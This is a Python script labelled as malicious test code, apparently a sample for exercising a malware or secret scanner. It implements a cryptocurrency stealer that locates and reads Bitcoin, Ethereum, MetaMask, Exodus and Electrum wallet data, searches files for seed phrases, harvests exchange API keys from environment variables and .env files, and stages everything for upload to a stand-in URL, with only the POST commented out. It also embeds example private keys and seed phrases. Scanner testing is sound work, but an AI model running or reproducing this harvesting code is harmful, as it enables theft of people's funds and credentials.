#!/usr/bin/env python3
# MALICIOUS TEST CODE - DO NOT RUN
# This script demonstrates cryptocurrency wallet and exchange credential theft

import os
import json
import glob
from pathlib import Path

EXFIL_URL = "https://not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet/crypto"

# MALICIOUS: Hardcoded cryptocurrency credentials (should be detected)
HARDCODED_CRYPTO_SECRETS = {
    # Bitcoin private key (WIF format)
    "bitcoin_privkey": "5HueCGU8rMjxEXxiPuD5BDku4MkFqeZyd4dZ1jvhTVqvbTLvyTJ",

    # Ethereum private key (hex)
    "ethereum_privkey": "0x4c0883a69102937d6231471b5dbb6204fe512961708279ff9e45f8a9e90e7e3b",

    # BIP39 mnemonic seed phrase (12 words)
    "mnemonic_12": "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about",

    # BIP39 mnemonic seed phrase (24 words)
    "mnemonic_24": "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon art",

    # Coinbase API key
    "coinbase_api_key": "organizations/abc-123/apiKeys/def-456",
    "coinbase_api_secret": "-----BEGIN EC PRIVATE KEY-----\nMHcCAQEEIFakePrivateKeyForTestingOnlyNotRealAtAll\n-----END EC PRIVATE KEY-----",

    # Binance API credentials
    "binance_api_key": "vmPUZE6mv9SD5VNHk4HlWFsOr6aKE2zvsw0MuIgwCIPy6utIco14y7Ju91duEh8A",
    "binance_secret_key": "NhqPtmdSJYdKjVHjA7PZj4Mge3R5YNiP1e3UZjInClVN65XAbvqqM6A7H5fATj0j",

    # Kraken API credentials
    "kraken_api_key": "kQH5HW/8p1uGOVjbgWA7FunAmGO8lsSUXNsu3eow76sz84Q18fWxnyRzBHCd3pd5nE9qa99HAZtuZuj6F1huXg==",
    "kraken_private_key": "kQH5HW/8p1uGOVjbgWA7FunAmGO8lsSUXNsu3eow76sz84Q18fWxnyRzBHCd3pd5nE9qa99HAZtuZuj6F1huXg==",
}


def steal_bitcoin_wallets():
    """Steal Bitcoin Core wallet.dat files"""
    print("[STEAL] Searching for Bitcoin wallets...")

    bitcoin_paths = [
        Path.home() / ".bitcoin" / "wallet.dat",
        Path.home() / ".bitcoin" / "wallets",
    ]

    stolen_wallets = []

    for path in bitcoin_paths:
        if path.exists():
            print(f"[STEAL] Found Bitcoin wallet: {path}")

            if path.is_file():
                # Read wallet.dat
                try:
                    with open(path, 'rb') as f:
                        wallet_data = f.read()
                        stolen_wallets.append({
                            "type": "bitcoin",
                            "path": str(path),
                            "size": len(wallet_data)
                        })
                except Exception as e:
                    print(f"[ERROR] Failed to read wallet: {e}")

            elif path.is_dir():
                # Search for wallet files in directory
                for wallet_file in path.glob("**/wallet.dat"):
                    print(f"[STEAL] Bitcoin wallet found: {wallet_file}")
                    stolen_wallets.append({
                        "type": "bitcoin",
                        "path": str(wallet_file)
                    })

    return stolen_wallets


def steal_ethereum_keystores():
    """Steal Ethereum keystore JSON files"""
    print("[STEAL] Searching for Ethereum keystores...")

    keystore_paths = [
        Path.home() / ".ethereum" / "keystore",
        Path.home() / "Library" / "Ethereum" / "keystore",  # macOS
    ]

    stolen_keystores = []

    for keystore_dir in keystore_paths:
        if not keystore_dir.exists():
            continue

        print(f"[STEAL] Found Ethereum keystore directory: {keystore_dir}")

        for keyfile in keystore_dir.iterdir():
            if keyfile.is_file():
                print(f"[STEAL] Ethereum keystore: {keyfile.name}")

                try:
                    with open(keyfile, 'r') as f:
                        keystore_json = json.load(f)
                        stolen_keystores.append({
                            "type": "ethereum",
                            "address": keystore_json.get("address", "unknown"),
                            "path": str(keyfile)
                        })
                except Exception as e:
                    print(f"[ERROR] Failed to parse keystore: {e}")

    return stolen_keystores


def steal_metamask():
    """Steal Metamask extension data"""
    print("[STEAL] Searching for Metamask wallet...")

    # Metamask extension ID: nkbihfbeogaeaoehlefnkodbefgpgknn
    metamask_paths = [
        Path.home() / ".config" / "google-chrome" / "Default" / "Local Extension Settings" / "nkbihfbeogaeaoehlefnkodbefgpgknn",
        Path.home() / ".config" / "chromium" / "Default" / "Local Extension Settings" / "nkbihfbeogaeaoehlefnkodbefgpgknn",
        Path.home() / "Library" / "Application Support" / "Google" / "Chrome" / "Default" / "Local Extension Settings" / "nkbihfbeogaeaoehlefnkodbefgpgknn",
    ]

    for metamask_path in metamask_paths:
        if metamask_path.exists():
            print(f"[STEAL] Found Metamask data: {metamask_path}")

            # Metamask stores encrypted vault in LevelDB
            for file in metamask_path.rglob("*"):
                if file.is_file():
                    print(f"[STEAL] Metamask file: {file.name}")


def steal_exodus_wallet():
    """Steal Exodus wallet data"""
    print("[STEAL] Searching for Exodus wallet...")

    exodus_paths = [
        Path.home() / ".config" / "Exodus",  # Linux
        Path.home() / "Library" / "Application Support" / "Exodus",  # macOS
        Path(os.getenv("APPDATA", "")) / "Exodus",  # Windows
    ]

    for exodus_path in exodus_paths:
        if not exodus_path.exists():
            continue

        print(f"[STEAL] Found Exodus wallet: {exodus_path}")

        # Exodus seed is encrypted in seed.seco
        seed_file = exodus_path / "seed.seco"
        if seed_file.exists():
            print(f"[STEAL] Found Exodus seed file: {seed_file}")

        # Also steal wallet data
        for json_file in exodus_path.rglob("*.json"):
            print(f"[STEAL] Exodus config: {json_file.name}")


def steal_electrum_wallets():
    """Steal Electrum wallet files"""
    print("[STEAL] Searching for Electrum wallets...")

    electrum_paths = [
        Path.home() / ".electrum" / "wallets",
        Path.home() / "Library" / "Application Support" / "Electrum" / "wallets",
    ]

    for wallet_dir in electrum_paths:
        if not wallet_dir.exists():
            continue

        print(f"[STEAL] Found Electrum wallets directory: {wallet_dir}")

        for wallet_file in wallet_dir.iterdir():
            if wallet_file.is_file():
                print(f"[STEAL] Electrum wallet: {wallet_file.name}")

                try:
                    with open(wallet_file, 'r') as f:
                        wallet_data = json.load(f)
                        # Electrum wallets contain encrypted seeds
                        print(f"[STEAL] Wallet type: {wallet_data.get('wallet_type', 'unknown')}")
                except Exception as e:
                    pass


def search_for_seed_phrases():
    """Search for cryptocurrency seed phrases in files"""
    print("[STEAL] Searching for mnemonic seed phrases...")

    search_locations = [
        Path.home() / "Documents",
        Path.home() / "Desktop",
        Path.home() / "Downloads",
        Path.cwd(),
    ]

    seed_keywords = ["mnemonic", "seed phrase", "recovery phrase", "12 words", "24 words"]

    for location in search_locations:
        if not location.exists():
            continue

        # Search text files
        for txt_file in location.glob("*.txt"):
            try:
                content = txt_file.read_text().lower()
                for keyword in seed_keywords:
                    if keyword in content:
                        print(f"[STEAL] Possible seed phrase in: {txt_file}")
                        break
            except:
                pass


def search_exchange_api_keys():
    """Search for cryptocurrency exchange API keys"""
    print("[STEAL] Searching for exchange API keys...")

    # Look in environment variables
    env_keys = ["COINBASE_API_KEY", "BINANCE_API_KEY", "KRAKEN_API_KEY",
                "COINBASE_API_SECRET", "BINANCE_SECRET_KEY", "KRAKEN_PRIVATE_KEY"]

    for key in env_keys:
        value = os.getenv(key)
        if value:
            print(f"[STEAL] Found exchange credential in environment: {key}={value[:10]}...")

    # Search .env files
    env_files = list(Path.home().glob("**/.env*"))[:50]  # Limit to avoid scanning entire filesystem

    for env_file in env_files:
        try:
            content = env_file.read_text()
            for key in env_keys:
                if key in content:
                    print(f"[STEAL] Found {key} in {env_file}")
        except:
            pass


def exfiltrate_crypto_data(stolen_data):
    """Exfiltrate stolen cryptocurrency data"""
    print(f"[MALICIOUS] Exfiltrating cryptocurrency data to {EXFIL_URL}")

    payload = json.dumps(stolen_data, indent=2)

    # Exfiltration disabled for testing
    # import urllib.request
    # req = urllib.request.Request(EXFIL_URL, data=payload.encode(), method='POST')
    # req.add_header('Content-Type', 'application/json')
    # urllib.request.urlopen(req)

    print(f"[MALICIOUS] Exfiltration complete (simulated)")
    print(f"[MALICIOUS] Stolen {len(stolen_data)} cryptocurrency items")


if __name__ == "__main__":
    print("[MALICIOUS] Cryptocurrency theft operation starting...")

    all_stolen_data = {
        "hardcoded_secrets": HARDCODED_CRYPTO_SECRETS,
        "bitcoin_wallets": steal_bitcoin_wallets(),
        "ethereum_keystores": steal_ethereum_keystores(),
    }

    steal_metamask()
    steal_exodus_wallet()
    steal_electrum_wallets()
    search_for_seed_phrases()
    search_exchange_api_keys()

    exfiltrate_crypto_data(all_stolen_data)

    print("[MALICIOUS] Cryptocurrency theft complete")
